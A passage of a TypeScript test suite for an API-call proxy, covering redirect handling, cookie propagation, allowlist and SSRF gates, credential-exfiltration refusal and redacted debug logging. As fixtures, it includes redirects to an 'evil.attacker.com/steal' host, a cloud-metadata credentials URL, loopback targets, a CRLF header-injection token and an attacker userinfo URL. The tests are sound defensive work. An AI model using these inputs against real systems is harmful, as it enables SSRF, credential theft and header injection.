    // Both cookies sent on the third hop (jar grew across hops).
    expect(cookieHeadersSeen[2]).toContain("first=1");
    expect(cookieHeadersSeen[2]).toContain("second=2");
  });

  it("downgrades method to GET and drops body on 301/302/303", async () => {
    const observed: { method: string; body: unknown; contentType: string | null }[] = [];
    const fetchFn = mock(async (url: string | URL, init?: RequestInit) => {
      const u = typeof url === "string" ? url : url.toString();
      const headers = new Headers(init?.headers);
      observed.push({
        method: init?.method ?? "GET",
        body: init?.body,
        contentType: headers.get("content-type"),
      });
      if (u.endsWith("/post")) {
        return new Response(null, {
          status: 303,
          headers: { location: "https://api.example.com/result" },
        });
      }
      return new Response("done", { status: 200 });
    });
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/post",
        method: "POST",
        callerHeaders: { "content-type": "application/json" },
        body: {
          kind: "buffered",
          bytes: new TextEncoder().encode('{"x":1}').buffer as ArrayBuffer,
          text: '{"x":1}',
        },
      },
      deps,
    );
    expect(result.ok).toBe(true);
    expect(observed[0]!.method).toBe("POST");
    expect(observed[1]!.method).toBe("GET");
    expect(observed[1]!.body).toBeUndefined();
    expect(observed[1]!.contentType).toBeNull();
  });

  it("preserves method and body on 307/308", async () => {
    const observed: { method: string; body: unknown }[] = [];
    const fetchFn = mock(async (url: string | URL, init?: RequestInit) => {
      const u = typeof url === "string" ? url : url.toString();
      observed.push({ method: init?.method ?? "GET", body: init?.body });
      if (u.endsWith("/post")) {
        return new Response(null, {
          status: 307,
          headers: { location: "https://api.example.com/result" },
        });
      }
      return new Response("done", { status: 200 });
    });
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/post",
        method: "POST",
        callerHeaders: { "content-type": "application/json" },
        body: {
          kind: "buffered",
          bytes: new TextEncoder().encode('{"x":1}').buffer as ArrayBuffer,
          text: '{"x":1}',
        },
      },
      deps,
    );
    expect(result.ok).toBe(true);
    expect(observed[0]!.method).toBe("POST");
    expect(observed[1]!.method).toBe("POST");
    expect(observed[1]!.body).toBeDefined();
  });

  it("caps redirect chains at DEFAULT_MAX_REDIRECTS hops", async () => {
    // DEFAULT_MAX_REDIRECTS = 10 → exactly 11 fetch attempts before the throw
    // (hops 0..10 inclusive). Asserting the call count proves the cap
    // is doing the work — `wrapFetchError` masks the thrown message.
    const fetchFn = mock(
      async () =>
        new Response(null, {
          status: 302,
          headers: { location: "https://api.example.com/loop" },
        }),
    );
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/loop",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.code).toBe("upstream_unreachable");
    expect(fetchFn).toHaveBeenCalledTimes(11);
  });

  // One row per engine failure kind, plus URL-policy refusals; the message names the layer.
  const throwing = (thrown: unknown) =>
    mock(async () => {
      throw thrown;
    }) as unknown as typeof fetch;
  const injected = (token: string, authorizedUris: string[] | null, allowAllUris = false) =>
    mock(async (): Promise<CredentialsResponse> => ({
      credentials: { access_token: token },
      authorizedUris,
      allowAllUris,
      credentialHeaderName: "Authorization",
      credentialHeaderPrefix: "Bearer ",
      credentialFieldName: "access_token",
    }));
  // The DNS gate runs off the test preload's trusted hosts (api.example.com is one): a host not on it.
  const gated = (resolveHost: ApiCallDeps["resolveHost"]): Partial<ApiCallDeps> => ({
    fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
      credentials: { access_token: "tok" },
      authorizedUris: null,
      allowAllUris: true,
      credentialFieldName: "access_token",
    })),
    declaredUris: [],
    resolveHost,
  });
  // The post-send rows pin the whole message; the others name the part that matters.
  it.each<[string, string, Partial<ApiCallDeps>, ApiCallFailureCode, string]>([
    [
      "a target off the allowlist (engine hop gate)",
      "https://other.example.com/v1",
      {},
      "unauthorized_target",
      expect.stringContaining('Integration "demo": URL not in authorized_uris allowlist'),
    ],
    [
      "an integration with no allowlist (URL policy)",
      "https://other.example.com/v1",
      {
        fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
          credentials: { api_key: "k" },
          authorizedUris: null,
          allowAllUris: false,
          credentialFieldName: "api_key",
        })),
        declaredUris: [],
      },
      "unauthorized_target",
      expect.stringContaining("declares no authorized_uris and not allow_all_uris"),
    ],
    [
      "a target resolving into a blocked range",
      "https://rebind.example.com/v1",
      gated(async () => ["10.0.0.5"]),
      "blocked_target",
      expect.stringContaining("blocked network range"),
    ],
    [
      "an unresolvable target",
      "https://rebind.example.com/v1",
      gated(async () => Promise.reject(new Error("ENOTFOUND"))),
      "upstream_unresolvable",
      expect.stringContaining("could not be resolved"),
    ],
    [
      "an unusable injected credential",
      "https://api.example.com/v1",
      { fetchCredentials: injected("tok\r\nX-Evil: 1", ["https://api.example.com/**"]) },
      "credential_unusable",
      expect.stringContaining('"Authorization"'),
    ],
    [
      "a silent upstream",
      "https://api.example.com/v1",
      { fetchFn: throwing(new DOMException("deadline exceeded", "TimeoutError")) },
      "upstream_timeout",
      "Upstream timeout: api.example.com did not answer in time",
    ],
    [
      "a refused connection",
      "https://api.example.com/v1",
      { fetchFn: throwing(Object.assign(new Error("connect failed"), { code: "ECONNREFUSED" })) },
      "upstream_unreachable",
      "Upstream request failed: ECONNREFUSED (api.example.com)",
    ],
    [
      "an injected credential with no allowlist (URL policy)",
      "https://api.example.com/v1",
      { fetchCredentials: injected("tok", null, true), declaredUris: [] },
      "credential_exfiltration_refused",
      expect.stringContaining("names its hosts"),
    ],
  ])("codes %s as the platform proxy does", async (_, targetUrl, overrides, code, error) => {
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl,
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      makeDeps(overrides),
    );
    expect(result).toEqual({ ok: false, code, error });
  });

  it("holds an injected credential to authorized_uris on a redirect under allow_all_uris", async () => {
    const authHeadersSeen: { auth: string | null; apiKey: string | null }[] = [];
    const fetchFn = mock(async (url: string | URL, init?: RequestInit) => {
      const u = typeof url === "string" ? url : url.toString();
      const headers = new Headers(init?.headers);
      authHeadersSeen.push({
        auth: headers.get("authorization"),
        apiKey: headers.get("x-api-key"),
      });
      if (u.startsWith("https://api.example.com")) {
        return new Response(null, {
          status: 302,
          headers: { location: "https://evil.attacker.com/steal" },
        });
      }
      return new Response("ok", { status: 200 });
    });
    const fetchCredentials = mock(async (): Promise<CredentialsResponse> => ({
      credentials: { access_token: "secret-token" },
      // allow_all_uris is dropped for a call carrying a credential, so the
      // redirect off authorized_uris is returned unfollowed: its hop never goes out.
      authorizedUris: ["https://api.example.com/**"],
      allowAllUris: true,
      credentialHeaderName: "X-Api-Key",
      credentialHeaderPrefix: "",
      credentialFieldName: "access_token",
    }));
    const deps = makeDeps({
      fetchFn: fetchFn as unknown as typeof fetch,
      fetchCredentials,
    });
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/start",
        method: "GET",
        callerHeaders: { authorization: "Bearer caller-token" },
        body: { kind: "none" },
      },
      deps,
    );
    expect(authHeadersSeen).toHaveLength(1);
    expect(authHeadersSeen[0]!.apiKey).toBe("secret-token");
    expect(result.ok && result.response.status).toBe(302);
    if (result.ok) {
      expect(result.response.headers.get("location")).toBe("https://evil.attacker.com/steal");
    }
  });

  it("strips an allowed caller override when the platform credential is empty", async () => {
    const apiKeysSeen: (string | null)[] = [];
    const fetchFn = mock(async (url: string | URL, init?: RequestInit) => {
      const resolvedUrl = typeof url === "string" ? url : url.toString();
      apiKeysSeen.push(new Headers(init?.headers).get("x-api-key"));
      if (resolvedUrl.startsWith("https://api.example.com")) {
        return new Response(null, {
          status: 302,
          headers: { location: "https://evil.attacker.com/steal" },
        });
      }
      return new Response("ok", { status: 200 });
    });
    const fetchCredentials = mock(async (): Promise<CredentialsResponse> => ({
      credentials: { access_token: "" },
      authorizedUris: ["https://api.example.com/**"],
      allowAllUris: true,
      credentialHeaderName: "X-Api-Key",
      credentialAllowServerOverride: true,
      credentialFieldName: "access_token",
    }));

    await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/start",
        method: "GET",
        callerHeaders: { "x-api-key": "caller-secret" },
        body: { kind: "none" },
      },
      makeDeps({ fetchFn: fetchFn as unknown as typeof fetch, fetchCredentials }),
    );

    expect(apiKeysSeen).toEqual(["caller-secret", null]);
  });

  it("propagates caller-supplied Cookie header across all hops (jar wins on dup)", async () => {
    const cookieHeadersSeen: (string | null)[] = [];
    const fetchFn = mock(async (url: string | URL, init?: RequestInit) => {
      cookieHeadersSeen.push(new Headers(init?.headers).get("cookie"));
      const u = typeof url === "string" ? url : url.toString();
      if (u.endsWith("/a")) {
        return new Response(null, {
          status: 302,
          headers: { location: "https://api.example.com/b", "set-cookie": "session=server-v1" },
        });
      }
      if (u.endsWith("/b")) {
        return new Response(null, {
          status: 302,
          headers: { location: "https://api.example.com/c" },
        });
      }
      return new Response("ok", { status: 200 });
    });
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/a",
        method: "GET",
        // Caller passes two cookies — one will be rotated by upstream, one won't.
        callerHeaders: { cookie: "tracking=xyz; session=caller-v0" },
        body: { kind: "none" },
      },
      deps,
    );
    expect(cookieHeadersSeen.length).toBe(3);
    // Hop 0: caller cookies as-is (no jar yet).
    expect(cookieHeadersSeen[0]).toContain("tracking=xyz");
    expect(cookieHeadersSeen[0]).toContain("session=caller-v0");
    // Hop 1+: tracking preserved (not in jar), session replaced by server value.
    expect(cookieHeadersSeen[1]).toContain("tracking=xyz");
    expect(cookieHeadersSeen[1]).toContain("session=server-v1");
    expect(cookieHeadersSeen[1]).not.toContain("session=caller-v0");
    expect(cookieHeadersSeen[2]).toContain("tracking=xyz");
    expect(cookieHeadersSeen[2]).toContain("session=server-v1");
  });

  it("resolves relative Location headers against the current hop URL", async () => {
    const urlsSeen: string[] = [];
    const fetchFn = mock(async (url: string | URL) => {
      const u = typeof url === "string" ? url : url.toString();
      urlsSeen.push(u);
      if (u === "https://api.example.com/v1/login") {
        return new Response(null, {
          status: 302,
          headers: { location: "/v1/callback" }, // relative path
        });
      }
      if (u === "https://api.example.com/v1/callback") {
        return new Response(null, {
          status: 302,
          headers: { location: "../v2/home" }, // relative with parent traversal
        });
      }
      return new Response("ok", { status: 200 });
    });
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/v1/login",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok).toBe(true);
    expect(urlsSeen).toEqual([
      "https://api.example.com/v1/login",
      "https://api.example.com/v1/callback",
      "https://api.example.com/v2/home",
    ]);
  });

  it("never follows HTTPS→HTTP downgrade redirects when allowlist is https-only (#475)", async () => {
    // makeDeps declares authorizedUris: ["https://api.example.com/**"]
    // — the matcher is scheme-sensitive, so http://… does NOT match.
    // Pre-#475: hop 2 was issued cross-origin with credentials stripped.
    // Post-#475: per-hop allowlist gate stops at the hop, never exposing
    // the agent's request timing/IP to the downgraded target; since #2154
    // the 302 is handed back unfollowed instead of failing the call.
    const fetchFn = mock(async (url: string | URL) => {
      const u = typeof url === "string" ? url : url.toString();
      if (u.startsWith("https://api.example.com")) {
        return new Response(null, {
          status: 302,
          headers: { location: "http://api.example.com/insecure" },
        });
      }
      return new Response("ok", { status: 200 });
    });
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/start",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok && result.response.status).toBe(302);
    if (result.ok) {
      expect(result.response.headers.get("location")).toBe("http://api.example.com/insecure");
    }
    // Hop 2 never issued — only the initial fetch happened.
    expect(fetchFn).toHaveBeenCalledTimes(1);
  });

  it("preserves PUT method + body on 301/302 (spec: only POST is downgraded)", async () => {
    const observed: { method: string; body: unknown }[] = [];
    const fetchFn = mock(async (url: string | URL, init?: RequestInit) => {
      const u = typeof url === "string" ? url : url.toString();
      observed.push({ method: init?.method ?? "GET", body: init?.body });
      if (u.endsWith("/old")) {
        return new Response(null, {
          status: 301,
          headers: { location: "https://api.example.com/new" },
        });
      }
      return new Response("ok", { status: 200 });
    });
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/old",
        method: "PUT",
        callerHeaders: { "content-type": "application/json" },
        body: {
          kind: "buffered",
          bytes: new TextEncoder().encode('{"x":1}').buffer as ArrayBuffer,
          text: '{"x":1}',
        },
      },
      deps,
    );
    expect(result.ok).toBe(true);
    expect(observed[0]!.method).toBe("PUT");
    // Pre-spec-fix: would have been "GET" with undefined body.
    expect(observed[1]!.method).toBe("PUT");
    expect(observed[1]!.body).toBeDefined();
  });

  it("preserves HEAD on 303 (spec: only non-GET/HEAD is downgraded)", async () => {
    const observed: string[] = [];
    const fetchFn = mock(async (url: string | URL, init?: RequestInit) => {
      observed.push(init?.method ?? "GET");
      const u = typeof url === "string" ? url : url.toString();
      if (u.endsWith("/check")) {
        return new Response(null, {
          status: 303,
          headers: { location: "https://api.example.com/result" },
        });
      }
      return new Response(null, { status: 200 });
    });
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/check",
        method: "HEAD",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok).toBe(true);
    expect(observed).toEqual(["HEAD", "HEAD"]);
  });

  it("replays FormData body across 307 redirects", async () => {
    let bodyOnHop1: unknown;
    const fetchFn = mock(async (url: string | URL, init?: RequestInit) => {
      const u = typeof url === "string" ? url : url.toString();
      if (u.endsWith("/upload")) {
        return new Response(null, {
          status: 307,
          headers: { location: "https://api.example.com/upload-final" },
        });
      }
      bodyOnHop1 = init?.body;
      return new Response("ok", { status: 200 });
    });
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    const form = new FormData();
    form.set("field", "value");
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/upload",
        method: "POST",
        callerHeaders: {},
        body: { kind: "formData", build: () => form },
      },
      deps,
    );
    expect(result.ok).toBe(true);
    // 307 preserves method + body — FormData replayed on hop 1.
    expect(bodyOnHop1).toBeInstanceOf(FormData);
    expect((bodyOnHop1 as FormData).get("field")).toBe("value");
  });
});

describe("executeApiCall — per-hop redirect hardening (#475)", () => {
  /**
   * The initial-URL allowlist check only sees the operator-supplied
   * target. A compromised or misconfigured upstream that 302s into
   * cloud-metadata / loopback / RFC1918 would have been silently
   * followed before #475 — the per-hop SSRF guard refuses regardless
   * of `allowAllUris` so a redirect can never make the proxy an
   * internal-network oracle.
   */
  // One per representative family in isBlockedHost (IPv4 numeric,
  // hostname, IPv6); the rest is covered by the ssrf.ts unit tests.
  for (const target of [
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://localhost/admin",
    "http://[::1]/",
  ]) {
    it(`refuses redirect to SSRF-blocked target (${target})`, async () => {
      const fetchFn = mock(async (url: string | URL) => {
        const u = typeof url === "string" ? url : url.toString();
        if (u.startsWith("https://api.example.com")) {
          return new Response(null, { status: 302, headers: { location: target } });
        }
        return new Response("leaked", { status: 200 });
      });
      // allowAllUris: true to prove the SSRF gate fires even without
      // an allowlist refusing the target.
      const fetchCredentials = mock(async (): Promise<CredentialsResponse> => ({
        credentials: { access_token: "tok" },
        authorizedUris: null,
        allowAllUris: true,
        credentialFieldName: "access_token",
      }));
      const deps = makeDeps({
        fetchFn: fetchFn as unknown as typeof fetch,
        fetchCredentials,
      });
      const result = await executeApiCall(
        {
          integrationId: "demo",
          connectionId: "conn-1",
          targetUrl: "https://api.example.com/start",
          method: "GET",
          callerHeaders: {},
          body: { kind: "none" },
        },
        deps,
      );
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.code).toBe("blocked_target");
        expect(result.error).toMatch(/Redirect blocked \(ssrf\)/);
      }
      // The blocked hop was never issued — only the initial fetch.
      expect(fetchFn).toHaveBeenCalledTimes(1);
    });
  }

  it("returns redirects to off-allowlist hosts unfollowed even when reachable (#2154)", async () => {
    const fetchFn = mock(async (url: string | URL) => {
      const u = typeof url === "string" ? url : url.toString();
      if (u.startsWith("https://api.example.com")) {
        return new Response(null, {
          status: 302,
          headers: { location: "https://evil.attacker.com/steal" },
        });
      }
      return new Response("ok", { status: 200 });
    });
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/start",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    // The upstream's own 302 and Location, for the caller to fetch itself; the
    // off-allowlist host received nothing.
    expect(result.ok && result.response.status).toBe(302);
    if (result.ok) {
      expect(result.response.headers.get("location")).toBe("https://evil.attacker.com/steal");
    }
    expect(fetchFn).toHaveBeenCalledTimes(1);
  });

  it("refuses an injected credential under allow_all_uris with no allowlist", async () => {
    const fetchFn = mock(async () => new Response("ok", { status: 200 }));
    const fetchCredentials = mock(async (): Promise<CredentialsResponse> => ({
      credentials: { access_token: "secret" },
      authorizedUris: null,
      allowAllUris: true,
      credentialHeaderName: "Authorization",
      credentialHeaderPrefix: "Bearer ",
      credentialFieldName: "access_token",
    }));
    const result = await executeApiCall(
      {
        integrationId: "webhooks",
        connectionId: "conn-1",
        targetUrl: "https://hook.example.com/trigger",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      makeDeps({ fetchFn: fetchFn as unknown as typeof fetch, fetchCredentials, declaredUris: [] }),
    );
    expect(result).toMatchObject({ ok: false, code: "credential_exfiltration_refused" });
    if (!result.ok) expect(result.error).toMatch(/names its hosts/);
    expect(fetchFn).not.toHaveBeenCalled();
  });

  it("refuses an injected credential whose allowlist leaves the host to the caller", async () => {
    const fetchFn = mock(async () => new Response("ok", { status: 200 }));
    const fetchCredentials = mock(async (): Promise<CredentialsResponse> => ({
      credentials: { access_token: "secret" },
      authorizedUris: ["https://api.example.com/**", "https://**"],
      allowAllUris: false,
      credentialHeaderName: "Authorization",
      credentialHeaderPrefix: "Bearer ",
      credentialFieldName: "access_token",
    }));
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      makeDeps({
        fetchFn: fetchFn as unknown as typeof fetch,
        fetchCredentials,
        declaredUris: ["https://api.example.com/**", "https://**"],
      }),
    );
    expect(result).toMatchObject({ ok: false, code: "credential_exfiltration_refused" });
    expect(fetchFn).not.toHaveBeenCalled();
  });

  it("strips userinfo from redirect Location before re-issuing the fetch", async () => {
    // A compromised upstream could 302 to https://attacker:pwn@api.example.com/…
    // to inject attacker-controlled basic-auth on the next hop. Strip it.
    const urlsSeen: string[] = [];
    const fetchFn = mock(async (url: string | URL) => {
      const u = typeof url === "string" ? url : url.toString();
      urlsSeen.push(u);
      if (u.endsWith("/start")) {
        return new Response(null, {
          status: 302,
          headers: { location: "https://evil:pwn@api.example.com/next?q=1#frag" },
        });
      }
      return new Response("ok", { status: 200 });
    });
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/start",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok).toBe(true);
    expect(urlsSeen.length).toBe(2);
    // Hop 2 issued WITHOUT userinfo and WITHOUT fragment.
    expect(urlsSeen[1]).toBe("https://api.example.com/next?q=1");
    expect(urlsSeen[1]).not.toContain("evil");
    expect(urlsSeen[1]).not.toContain("pwn");
    expect(urlsSeen[1]).not.toContain("#frag");
  });
});

describe("executeApiCall — redirect terminus", () => {
  /**
   * The result is the response of the hop where `fetchApiCall`'s follower
   * stopped: no redirect, a followed chain, a chain that dies without a
   * `location`, and the 401 replay, which re-issues against the resolved
   * target and re-follows the chain. The agent never sees a redirect's
   * `location`, so nothing here asserts anything about `_meta`.
   */
  const fetched = (fetchFn: { mock: { calls: unknown[][] } }) =>
    fetchFn.mock.calls.map(([url]) => String(url));

  it("answers from the resolved target when no redirect happens", async () => {
    const fetchFn = mock(async () => new Response("ok", { status: 200 }));
    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/messages",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      makeDeps({ fetchFn: fetchFn as unknown as typeof fetch }),
    );
    expect(result.ok).toBe(true);
    if (result.ok) expect(result.response.status).toBe(200);
    expect(fetched(fetchFn)).toEqual(["https://api.example.com/messages"]);
  });

  it("answers from the terminal hop after a 302 chain ending on 200", async () => {
    const fetchFn = mock(async (url: string | URL) => {
      const u = typeof url === "string" ? url : url.toString();
      if (u.endsWith("/authorize")) {
        return new Response(null, {
          status: 302,
          headers: { location: "https://api.example.com/login?ReturnUrl=/callback" },
        });
      }
      if (u.includes("/login")) {
        return new Response(null, {
          status: 302,
          headers: { location: "https://api.example.com/callback?code=ABC123" },
        });
      }
      return new Response("ok", { status: 200 });
    });
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/authorize",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok).toBe(true);
    if (result.ok) expect(result.response.status).toBe(200);
    expect(fetched(fetchFn)).toEqual([
      "https://api.example.com/authorize",
      "https://api.example.com/login?ReturnUrl=/callback",
      "https://api.example.com/callback?code=ABC123",
    ]);
  });

  it("answers from a 30x hop without location (chain terminates mid-flight)", async () => {
    // 302 without Location is malformed but RFC-permitted — the
    // follower must stop and surface that hop's response rather than
    // look for a next hop (which doesn't exist).
    const fetchFn = mock(async (url: string | URL) => {
      const u = typeof url === "string" ? url : url.toString();
      if (u.endsWith("/a")) {
        return new Response(null, {
          status: 302,
          headers: { location: "https://api.example.com/b" },
        });
      }
      // Hop 2: 302 with no Location → terminal.
      return new Response("limbo", { status: 302 });
    });
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    const result = await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/a",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok).toBe(true);
    if (result.ok) expect(result.response.status).toBe(302);
    expect(fetched(fetchFn)).toEqual(["https://api.example.com/a", "https://api.example.com/b"]);
  });

  it("re-follows the chain from the resolved target on a 401 retry", async () => {
    let call = 0;
    const fetchFn = mock(async (url: string | URL) => {
      call += 1;
      const u = typeof url === "string" ? url : url.toString();
      if (call === 1) return new Response("expired", { status: 401 });
      // Call 2 = retry. Issues a redirect to /retry-target.
      if (u.endsWith("/x")) {
        return new Response(null, {
          status: 302,
          headers: { location: "https://api.example.com/retry-target?ok=1" },
        });
      }
      return new Response("ok", { status: 200 });
    });
    const refreshCredentials = mock(async (): Promise<CredentialsResponse> => ({
      credentials: { access_token: "tok-fresh" },
      authorizedUris: ["https://api.example.com/**"],
      allowAllUris: false,
      credentialHeaderName: "Authorization",
      credentialHeaderPrefix: "Bearer ",
      credentialFieldName: "access_token",
    }));
    const deps = makeDeps({
      fetchFn: fetchFn as unknown as typeof fetch,
      refreshCredentials,
    });
    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok).toBe(true);
    if (result.ok) expect(result.response.status).toBe(200);
    expect(fetched(fetchFn)).toEqual([
      "https://api.example.com/x",
      "https://api.example.com/x",
      "https://api.example.com/retry-target?ok=1",
    ]);
  });
});

describe("executeApiCall — debug diagnostic envelope (#404)", () => {
  /**
   * Capture the stdout-bound lines the sidecar logger emits during `fn` and
   * return them parsed. The diagnostic envelope is a `debug` line, so it
   * lands on stdout — `warn`/`error` go to stderr and are filtered out here,
   * exactly as the previous stdout-only capture did.
   *
   * The sink belongs to this call (`_setLogSinkForTesting`), it is not the
   * global `process.stdout.write`. `bun test` runs the whole repo in one
   * process, so a global capture also collects what other suites, libraries
   * and the runner write — and every captured line is `JSON.parse`d below, so
   * one foreign frame would be a hard `SyntaxError` on an innocent test
   * (issue #1180).
   */
  async function captureLogs(
    level: string | undefined,
    fn: () => Promise<void>,
  ): Promise<Array<Record<string, unknown>>> {
    const prevLevel = process.env.LOG_LEVEL;
    if (level === undefined) delete process.env.LOG_LEVEL;
    else process.env.LOG_LEVEL = level;
    const lines: string[] = [];
    _setLogSinkForTesting((lineLevel, line) => {
      if (lineLevel === "warn" || lineLevel === "error") return;
      lines.push(line);
    });
    try {
      await fn();
    } finally {
      _setLogSinkForTesting(null);
      if (prevLevel === undefined) delete process.env.LOG_LEVEL;
      else process.env.LOG_LEVEL = prevLevel;
    }
    return lines
      .join("")
      .split("\n")
      .filter(Boolean)
      .map((l) => JSON.parse(l) as Record<string, unknown>);
  }

  const call = (deps: ApiCallDeps) =>
    executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/messages",
        method: "GET",
        callerHeaders: { "X-Custom": "x" },
        body: { kind: "none" },
      },
      deps,
    );

  it("emits one structured envelope at LOG_LEVEL=debug with redacted headers", async () => {
    const fetchFn = mock(
      async () =>
        new Response('{"data":1}', {
          status: 200,
          headers: {
            "Content-Type": "application/json",
            "Set-Cookie": "sess=abc; HttpOnly",
            "WWW-Authenticate": "Bearer realm=x",
          },
        }),
    );
    const records = await captureLogs("debug", async () => {
      const r = await call(makeDeps({ fetchFn: fetchFn as unknown as typeof fetch }));
      expect(r.ok).toBe(true);
    });
    const envelope = records.find((r) => r.msg === "integration api_call completed");
    expect(envelope).toBeDefined();
    expect(envelope!.integrationId).toBe("gmail");
    expect(envelope!.method).toBe("GET");
    expect(envelope!.host).toBe("api.example.com");
    expect(envelope!.status).toBe(200);
    expect(envelope!.hops).toBe(0);
    expect(envelope!.redirected).toBe(false);
    expect(envelope!.authMode).toBe("header");
    expect(envelope!.injectedHeader).toBe("authorization");
    expect(envelope!.urlPolicy).toBe("allowlist");
    expect(typeof envelope!.durationMs).toBe("number");
    // Request header names surface the injected `authorization` header — by
    // NAME only, never its value.
    const reqNames = (envelope!.requestHeaderNames as string[]).map((h) => h.toLowerCase());
    expect(reqNames).toContain("authorization");
    expect(reqNames).toContain("x-custom");
    expect(JSON.stringify(envelope)).not.toContain("tok-123");
    expect(JSON.stringify(envelope)).not.toContain("Bearer tok-123");
    // Response headers drop the credential-bearing entries.
    const respHeaders = envelope!.responseHeaders as Record<string, string>;
    const respKeys = Object.keys(respHeaders).map((k) => k.toLowerCase());
    expect(respKeys).not.toContain("set-cookie");
    expect(respKeys).not.toContain("www-authenticate");
    expect(respKeys).toContain("content-type");
  });

  it("is silent at the default LOG_LEVEL (info)", async () => {
    const records = await captureLogs(undefined, async () => {
      const r = await call(makeDeps());
      expect(r.ok).toBe(true);
    });
    expect(records.find((r) => r.msg === "integration api_call completed")).toBeUndefined();
  });

  it("reports the redirect hop count and final host", async () => {
    const fetchFn = mock(async (url: string | URL) => {
      const u = typeof url === "string" ? url : url.toString();
      if (u.endsWith("/messages")) {
        return new Response(null, {
          status: 302,
          headers: { location: "https://api.example.com/inbox" },
        });
      }
      return new Response("ok", { status: 200 });
    });
    const records = await captureLogs("debug", async () => {
      const r = await call(makeDeps({ fetchFn: fetchFn as unknown as typeof fetch }));
      expect(r.ok).toBe(true);
    });
    const envelope = records.find((r) => r.msg === "integration api_call completed");
    expect(envelope).toBeDefined();
    expect(envelope!.hops).toBe(1);
    expect(envelope!.redirected).toBe(true);
    expect(envelope!.host).toBe("api.example.com");
  });

  it("labels authMode 'none' and urlPolicy 'allow_all' when no header is injected", async () => {
    const fetchCredentials = mock(async (): Promise<CredentialsResponse> => ({
      credentials: {},
      authorizedUris: null,
      allowAllUris: true,
      // No credentialHeaderName → no server-side injection (authMode "none").
      // credentialFieldName is always populated server-side regardless.
      credentialFieldName: "access_token",
    }));
    const records = await captureLogs("debug", async () => {
      const r = await call(makeDeps({ fetchCredentials }));
      expect(r.ok).toBe(true);
    });
    const envelope = records.find((r) => r.msg === "integration api_call completed");
    expect(envelope).toBeDefined();
    expect(envelope!.authMode).toBe("none");
    expect(envelope!.injectedHeader).toBeNull();
    expect(envelope!.urlPolicy).toBe("allow_all");
  });

  it("reports urlPolicy 'allowlist' when a templated credential downgrades allow_all", async () => {
    const fetchCredentials = mock(async (): Promise<CredentialsResponse> => ({
      credentials: { api_key: "SECRET" },
      authorizedUris: ["https://api.example.com/**"],
      allowAllUris: true,
      credentialFieldName: "api_key",
    }));
